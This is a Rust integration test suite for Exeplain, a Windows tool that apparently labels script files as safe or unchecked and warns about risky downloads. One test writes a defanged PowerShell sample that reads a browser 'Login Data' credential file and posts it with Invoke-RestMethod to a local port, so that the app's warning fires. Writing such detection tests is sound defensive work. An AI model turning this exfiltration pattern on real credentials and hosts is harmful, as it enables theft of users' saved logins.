#![cfg(windows)]

use std::{
    env, fs,
    path::{Path, PathBuf},
    process::{Child, Command},
    sync::Mutex,
    thread,
    time::{Duration, Instant, SystemTime},
};

use windows::{
    Win32::{
        Foundation::{HWND, LPARAM, POINT, RECT, WPARAM},
        Graphics::Gdi::{
            BI_RGB, BITMAPINFO, BITMAPINFOHEADER, BitBlt, CAPTUREBLT, CreateCompatibleBitmap,
            CreateCompatibleDC, DIB_RGB_COLORS, DeleteDC, DeleteObject, GetDC, GetDIBits,
            ReleaseDC, SRCCOPY, SelectObject,
        },
        System::Com::{
            CLSCTX_INPROC_SERVER, COINIT_MULTITHREADED, CoCreateInstance, CoInitializeEx,
        },
        UI::{
            Accessibility::{
                CUIAutomation8, IUIAutomation, IUIAutomationElement, TreeScope_Descendants,
                UIA_ListItemControlTypeId,
            },
            HiDpi::{DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2, SetProcessDpiAwarenessContext},
            Input::KeyboardAndMouse::{
                INPUT, INPUT_0, INPUT_MOUSE, MOUSEEVENTF_LEFTDOWN, MOUSEEVENTF_LEFTUP, MOUSEINPUT,
                SendInput, VK_RETURN,
            },
            Shell::ShellExecuteW,
            WindowsAndMessaging::{
                FindWindowW, GA_ROOT, GetAncestor, GetClassNameW, GetCursorPos,
                GetForegroundWindow, GetSystemMetrics, GetWindowRect, GetWindowTextW, IsWindow,
                IsWindowVisible, PostMessageW, SM_CXSCREEN, SM_CYSCREEN, SW_SHOWNORMAL,
                SetCursorPos, SetForegroundWindow, WM_CLOSE, WM_COMMAND, WM_KEYDOWN,
                WindowFromPoint,
            },
        },
    },
    core::{HSTRING, w},
};

static MOUSE: Mutex<()> = Mutex::new(());

struct Stage {
    app: Child,
    folder: PathBuf,
    explorer: HWND,
    automation: IUIAutomation,
}

impl Drop for Stage {
    fn drop(&mut self) {
        let _ = self.app.kill();
        let _ = self.app.wait();
        unsafe {
            let _ = PostMessageW(
                Some(self.explorer),
                WM_CLOSE,
                Default::default(),
                Default::default(),
            );
        }
        let start = Instant::now();
        while unsafe { IsWindow(Some(self.explorer)) }.as_bool()
            && start.elapsed() < Duration::from_secs(10)
        {
            thread::sleep(Duration::from_millis(50));
        }
        let _ = fs::remove_dir_all(&self.folder);
    }
}

fn wait<T>(what: &str, attempt: impl FnMut() -> Option<T>) -> T {
    wait_for(20, what, attempt)
}

fn wait_for<T>(seconds: u64, what: &str, mut attempt: impl FnMut() -> Option<T>) -> T {
    let start = Instant::now();
    loop {
        if let Some(found) = attempt() {
            return found;
        }
        if start.elapsed() > Duration::from_secs(seconds) {
            picture("failed");
            describe();
            panic!("gave up waiting for {what}");
        }
        thread::sleep(Duration::from_millis(50));
    }
}

fn popup() -> Option<(HWND, String)> {
    unsafe {
        let window = FindWindowW(w!("ExeplainPopup"), None).ok()?;
        if !IsWindowVisible(window).as_bool() {
            return None;
        }
        let mut text = [0u16; 200];
        let length = GetWindowTextW(window, &mut text) as usize;
        Some((window, String::from_utf16_lossy(&text[..length])))
    }
}

fn describe() {
    unsafe {
        let mut pointer = POINT::default();
        let _ = GetCursorPos(&mut pointer);
        let under = GetAncestor(WindowFromPoint(pointer), GA_ROOT);
        for (what, window) in [("front", GetForegroundWindow()), ("under", under)] {
            let mut name = [0u16; 64];
            let length = GetClassNameW(window, &mut name) as usize;
            println!(
                "{what}: {window:?} {}",
                String::from_utf16_lossy(&name[..length])
            );
        }
        println!("pointer: {pointer:?}, popup: {:?}", popup());
    }
}

fn area(window: HWND) -> RECT {
    let mut area = RECT::default();
    unsafe { GetWindowRect(window, &mut area).unwrap() };
    area
}

fn picture(name: &str) {
    let Some(folder) = env::var_os("EXEPLAIN_PICTURES") else {
        return;
    };
    unsafe {
        let (width, height) = (GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN));
        let screen = GetDC(None);
        let memory = CreateCompatibleDC(Some(screen));
        let bitmap = CreateCompatibleBitmap(screen, width, height);
        SelectObject(memory, bitmap.into());
        BitBlt(
            memory,
            0,
            0,
            width,
            height,
            Some(screen),
            0,
            0,
            SRCCOPY | CAPTUREBLT,
        )
        .unwrap();
        let header = BITMAPINFOHEADER {
            biSize: size_of::<BITMAPINFOHEADER>() as u32,
            biWidth: width,
            biHeight: height,
            biPlanes: 1,
            biBitCount: 32,
            biCompression: BI_RGB.0,
            ..Default::default()
        };
        let mut info = BITMAPINFO {
            bmiHeader: header,
            ..Default::default()
        };
        let mut pixels = vec![0u8; (width * height * 4) as usize];
        GetDIBits(
            memory,
            bitmap,
            0,
            height as u32,
            Some(pixels.as_mut_ptr().cast()),
            &mut info,
            DIB_RGB_COLORS,
        );
        let _ = DeleteDC(memory);
        let _ = DeleteObject(bitmap.into());
        ReleaseDC(None, screen);
        let mut file = b"BM".to_vec();
        file.extend((54 + pixels.len() as u32).to_le_bytes());
        file.extend(0u32.to_le_bytes());
        file.extend(54u32.to_le_bytes());
        file.extend(40u32.to_le_bytes());
        file.extend(width.to_le_bytes());
        file.extend(height.to_le_bytes());
        file.extend(1u16.to_le_bytes());
        file.extend(32u16.to_le_bytes());
        file.extend([0u8; 24]);
        file.extend(pixels);
        fs::create_dir_all(&folder).unwrap();
        fs::write(Path::new(&folder).join(format!("{name}.bmp")), file).unwrap();
    }
}

impl Stage {
    fn open() -> Self {
        unsafe {
            let _ = SetProcessDpiAwarenessContext(DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2);
            CoInitializeEx(None, COINIT_MULTITHREADED).unwrap();
        }
        let folder = env::temp_dir().join("exeplain-hover");
        let _ = fs::remove_dir_all(&folder);
        fs::create_dir_all(&folder).unwrap();
        fs::write(
            folder.join("hello.cmd"),
            "@echo off\r\necho Hello\r\npause\r\n",
        )
        .unwrap();
        fs::write(folder.join("hello.txt"), "Hello").unwrap();
        fs::write(folder.join("tidy.cmd"), "del /q *.tmp\r\n").unwrap();
        let app = Command::new(env!("CARGO_BIN_EXE_exeplain"))
            .arg("--here")
            .spawn()
            .unwrap();
        Command::new("explorer.exe").arg(&folder).status().unwrap();
        let explorer = wait("File Explorer", || unsafe {
            FindWindowW(w!("CabinetWClass"), None).ok()
        });
        let automation = unsafe { CoCreateInstance(&CUIAutomation8, None, CLSCTX_INPROC_SERVER) };
        let stage = Self {
            app,
            folder,
            explorer,
            automation: automation.unwrap(),
        };
        wait("the files", || (stage.items().len() == 3).then_some(()));
        unsafe {
            let _ = SetForegroundWindow(explorer);
        }
        stage
    }

    fn items(&self) -> Vec<IUIAutomationElement> {
        unsafe {
            let Ok(root) = self.automation.ElementFromHandle(self.explorer) else {
                return vec![];
            };
            let everything = self.automation.CreateTrueCondition().unwrap();
            let Ok(found) = root.FindAll(TreeScope_Descendants, &everything) else {
                return vec![];
            };
            (0..found.Length().unwrap_or(0))
                .filter_map(|index| found.GetElement(index).ok())
                .filter(|item| item.CurrentControlType() == Ok(UIA_ListItemControlTypeId))
                .filter(|item| {
                    item.CurrentName().is_ok_and(|name| {
                        let name = String::from_utf16_lossy(&name);
                        name.starts_with("hello") || name.starts_with("tidy")
                    })
                })
                .collect()
        }
    }

    fn point_at(&self, row: usize) {
        let item = &self.items()[row];
        let place = unsafe { item.CurrentBoundingRectangle().unwrap() };
        let (name, id) = unsafe { (item.CurrentName(), item.CurrentAutomationId()) };
        println!("row {row}: {place:?} {name:?} {id:?}");
        glide(POINT {
            x: place.left + 60,
            y: (place.top + place.bottom) / 2,
        });
    }
}

fn glide(to: POINT) {
    for step in (0..5).rev() {
        unsafe { SetCursorPos(to.x + step * 2, to.y).unwrap() };
        thread::sleep(Duration::from_millis(15));
    }
}

fn click() {
    let press = |flags| INPUT {
        r#type: INPUT_MOUSE,
        Anonymous: INPUT_0 {
            mi: MOUSEINPUT {
                dwFlags: flags,
                ..Default::default()
            },
        },
    };
    let inputs = [press(MOUSEEVENTF_LEFTDOWN), press(MOUSEEVENTF_LEFTUP)];
    unsafe { SendInput(&inputs, size_of::<INPUT>() as i32) };
}

#[test]
#[ignore = "moves the mouse and opens File Explorer"]
fn answers_beside_the_file() {
    let _mouse = MOUSE.lock();
    let stage = Stage::open();

    stage.point_at(0);
    let (window, _) = wait("the answer for hello.cmd", || {
        popup().filter(|(_, text)| text == "hello.cmd: We think it’s safe")
    });
    thread::sleep(Duration::from_millis(1200));
    picture("safe");

    let small = area(window);
    glide(POINT {
        x: small.right - 24,
        y: (small.top + small.bottom) / 2,
    });
    thread::sleep(Duration::from_millis(400));
    assert!(popup().is_some(), "the popup closed on the way to it");
    click();
    wait("the reason", || {
        (area(window).bottom - area(window).top > (small.bottom - small.top) * 2).then_some(())
    });
    thread::sleep(Duration::from_millis(400));
    picture("why");

    stage.point_at(1);
    wait("no answer for hello.txt", || {
        popup().is_none().then_some(())
    });
    thread::sleep(Duration::from_millis(800));
    assert_eq!(popup().map(|(_, text)| text), None);

    stage.point_at(2);
    wait("the answer for tidy.cmd", || {
        popup().filter(|(_, text)| text == "tidy.cmd: Not checked yet")
    });
    thread::sleep(Duration::from_millis(300));
    picture("unchecked");

    unsafe { SetCursorPos(2, 2).unwrap() };
    wait("the popup to close", || popup().is_none().then_some(()));
}

fn warning() -> Option<HWND> {
    unsafe {
        FindWindowW(w!("ExeplainWarning"), None)
            .ok()
            .filter(|window| IsWindowVisible(*window).as_bool())
    }
}

fn choose(window: HWND, button: usize) {
    unsafe { PostMessageW(Some(window), WM_COMMAND, WPARAM(button), LPARAM(0)).unwrap() };
    wait("the warning to close", || warning().is_none().then_some(()));
}

#[test]
#[ignore = "writes to the Downloads folder"]
fn warns_about_a_dangerous_download() {
    let _mouse = MOUSE.lock();
    let mut app = Command::new(env!("CARGO_BIN_EXE_exeplain"))
        .arg("--here")
        .spawn()
        .unwrap();
    wait("Exeplain to start", || unsafe {
        FindWindowW(w!("ExeplainPopup"), None).ok()
    });
    thread::sleep(Duration::from_secs(1));
    let downloads = PathBuf::from(env::var_os("USERPROFILE").unwrap()).join("Downloads");
    fs::create_dir_all(&downloads).unwrap();
    let file = downloads.join("exeplain-test.ps1");
    let now = SystemTime::UNIX_EPOCH.elapsed().unwrap().as_nanos();
    let source = |mark: &str| {
        format!(
            "$f = 'C:\\nowhere\\{mark}{now}\\Login Data'\r\nInvoke-RestMethod http://localhost:9 -Method Post -InFile $f\r\n"
        )
    };

    fs::write(&file, source("a")).unwrap();
    let window = wait("a warning", warning);
    thread::sleep(Duration::from_millis(700));
    picture("danger");
    choose(window, 101);
    assert!(file.exists());

    fs::remove_file(&file).unwrap();
    fs::write(&file, source("a")).unwrap();
    thread::sleep(Duration::from_secs(4));
    assert!(warning().is_none(), "it warned twice about a kept file");

    fs::remove_file(&file).unwrap();
    fs::write(&file, source("b")).unwrap();
    let window = wait("a second warning", warning);
    thread::sleep(Duration::from_millis(300));
    let enter = WPARAM(VK_RETURN.0.into());
    unsafe { PostMessageW(Some(window), WM_KEYDOWN, enter, LPARAM(0)).unwrap() };
    wait("the file to be deleted", || (!file.exists()).then_some(()));

    app.kill().unwrap();
    app.wait().unwrap();
}

#[test]
#[ignore = "downloads the AI"]
fn reads_a_file_with_the_ai() {
    let _mouse = MOUSE.lock();
    let stage = Stage::open();
    let titled = |wanted: &str| popup().filter(|(_, text)| text.contains(wanted));

    stage.point_at(2);
    let (window, _) = wait("the answer for tidy.cmd", || titled("Not checked yet"));
    thread::sleep(Duration::from_millis(300));
    let place = area(window);
    glide(POINT {
        x: place.right - 90,
        y: (place.top + place.bottom) / 2,
    });
    thread::sleep(Duration::from_millis(200));
    click();
    let question = wait("the download question", warning);
    thread::sleep(Duration::from_millis(500));
    picture("question");
    choose(question, 100);

    unsafe {
        let _ = SetForegroundWindow(stage.explorer);
    }
    stage.point_at(2);
    wait("the download to show", || titled("Downloading the AI"));
    picture("downloading");
    let (window, _) = wait_for(400, "the AI's answer", || titled("Not sure about this one"));
    let place = area(window);
    glide(POINT {
        x: place.right - 24,
        y: (place.top + place.bottom) / 2,
    });
    thread::sleep(Duration::from_millis(200));
    click();
    thread::sleep(Duration::from_millis(500));
    picture("reading");
}

fn dialog(title: &str) -> HWND {
    wait(title, || {
        let window = warning()?;
        let mut text = [0u16; 200];
        let length = unsafe { GetWindowTextW(window, &mut text) } as usize;
        (String::from_utf16_lossy(&text[..length]) == title).then_some(window)
    })
}

fn what_does_this_do(file: &Path) {
    let result = unsafe {
        ShellExecuteW(
            None,
            w!("Exeplain"),
            &HSTRING::from(file),
            None,
            None,
            SW_SHOWNORMAL,
        )
    };
    assert!(result.0 as usize > 32, "the menu item is missing");
}

#[test]
#[ignore = "installs and removes Exeplain"]
fn installs_explains_and_uninstalls() {
    let _mouse = MOUSE.lock();
    unsafe {
        let _ = SetProcessDpiAwarenessContext(DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2);
    }
    let local = PathBuf::from(env::var_os("LOCALAPPDATA").unwrap());
    let data = local.join("Exeplain");
    let program = local.join(r"Programs\Exeplain\exeplain.exe");
    let shortcut = PathBuf::from(env::var_os("APPDATA").unwrap())
        .join(r"Microsoft\Windows\Start Menu\Programs\Exeplain.lnk");
    let _ = fs::remove_dir_all(&data);
    fs::create_dir_all(&data).unwrap();
    fs::write(data.join("kept.txt"), "").unwrap();
    let files = env::temp_dir().join("exeplain-install");
    fs::create_dir_all(&files).unwrap();
    let (hello, tidy) = (files.join("hello.cmd"), files.join("tidy.cmd"));
    fs::write(&hello, "@echo off\r\necho Hello\r\n").unwrap();
    fs::write(&tidy, "del /q *.tmp\r\n").unwrap();

    let download = env!("CARGO_BIN_EXE_exeplain");
    let mut setup = Command::new(download).spawn().unwrap();
    let question = dialog("Install Exeplain?");
    thread::sleep(Duration::from_millis(500));
    picture("install");
    choose(question, 100);
    let done = dialog("Exeplain is ready");
    thread::sleep(Duration::from_millis(500));
    picture("ready");
    choose(done, 100);
    setup.wait().unwrap();
    assert!(program.exists() && shortcut.exists());
    wait("the installed copy to start", || unsafe {
        FindWindowW(w!("ExeplainPopup"), None).ok()
    });

    let mut setup = Command::new(download).spawn().unwrap();
    choose(dialog("Exeplain is ready"), 100);
    setup.wait().unwrap();

    let newer = files.join("newer.exe");
    let mut bytes = fs::read(download).unwrap();
    bytes.extend([0; 16]);
    fs::write(&newer, &bytes).unwrap();
    let mut setup = Command::new(&newer).spawn().unwrap();
    choose(dialog("Update Exeplain?"), 100);
    choose(dialog("Exeplain is ready"), 100);
    setup.wait().unwrap();
    assert!(
        fs::read(&program).unwrap() == bytes,
        "the update wasn't put in place"
    );
    wait("the updated copy to start", || unsafe {
        FindWindowW(w!("ExeplainPopup"), None).ok()
    });

    glide(POINT { x: 300, y: 300 });
    what_does_this_do(&hello);
    wait("the answer for hello.cmd", || {
        popup().filter(|(_, text)| text == "hello.cmd: We think it’s safe")
    });
    thread::sleep(Duration::from_millis(1500));
    picture("asked");
    assert!(popup().is_some(), "the answer closed by itself");
    click();
    wait("the answer to close", || popup().is_none().then_some(()));

    what_does_this_do(&tidy);
    choose(dialog("Download Exeplain’s AI?"), 101);
    wait("tidy.cmd to stay unchecked", || {
        popup().filter(|(_, text)| text == "tidy.cmd: Not checked yet")
    });

    let mut remover = Command::new(&program).arg("--uninstall").spawn().unwrap();
    let question = dialog("Remove Exeplain?");
    thread::sleep(Duration::from_millis(500));
    picture("remove");
    choose(question, 100);
    choose(dialog("Exeplain has been removed"), 100);
    remover.wait().unwrap();
    assert!(!program.exists() && !shortcut.exists() && !data.exists());
    assert!(!program.parent().unwrap().exists());
    assert!(unsafe { FindWindowW(w!("ExeplainPopup"), None) }.is_err());
    for (key, name) in [
        (
            r"HKCU\Software\Microsoft\Windows\CurrentVersion\Uninstall\Exeplain",
            None,
        ),
        (
            r"HKCU\Software\Classes\SystemFileAssociations\.cmd\shell\Exeplain",
            None,
        ),
        (
            r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
            Some("Exeplain"),
        ),
    ] {
        let mut query = Command::new("reg");
        query.args(["query", key]);
        if let Some(name) = name {
            query.args(["/v", name]);
        }
        assert!(!query.status().unwrap().success(), "{key} was left behind");
    }
    fs::remove_dir_all(&files).unwrap();
}
